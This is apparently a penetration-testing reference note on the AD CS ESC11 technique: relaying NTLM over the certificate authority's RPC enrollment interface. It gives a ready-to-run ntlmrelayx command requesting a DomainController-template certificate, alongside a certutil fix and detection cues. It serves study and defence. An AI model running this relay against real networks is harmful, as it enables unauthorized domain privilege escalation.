---
note_id: AD-4C-03
title: "AD CS ESC11 (RPC enrollment relay exposure)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: false
tools: [certipy]
canvas_node_id: 6d74747f66ee
tags: [active-directory, technique, phase/privesc, mitre/T1649]
---

# AD CS ESC11 (RPC enrollment relay exposure)

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`
> **Detection:** Review RPC enrollment privacy enforcement and correlate NTLM authentication, RPC enrollment traffic and CA issuance.

---

### Affected object / attribute
**CA RPC interface (ICertPassage)** — lack of packet integrity/privacy enforcement.

### Concept (deep)
The CA RPC interface does **not enforce packet integrity**. Relay NTLM over **RPC** to request certificates — effective where HTTP enrolment is disabled but RPC enrolment is exposed.

### Commands
```bash
# ── Relay over RPC ───────────────────────────────────────────────────
ntlmrelayx.py -t rpc://10.10.10.20 -rpc-mode ICPR \
  -smb2support --adcs --template DomainController

# ── Fix: enforce encrypted RPC ───────────────────────────────────────
certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST
# Restart CertSvc.
```

### Detection
NTLM on CA RPC (TCP 135 → high port); **4886** issued to a non-requester.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Upstream / Prerequisites:** [[AD CS ESC5 (PKI object permissions)]] *(PKI / RPC relay)*
- **Downstream / Next Steps:** [[Certighost]] *(CA RPC / relay)*
- **Related Concepts:** [[ADCS ESC8 (NTLM relay to CA web enrollment)]], [[Certighost]]
- **Tools Used:** [[Certipy]]
- **Visual Map:** [[AD.canvas]]
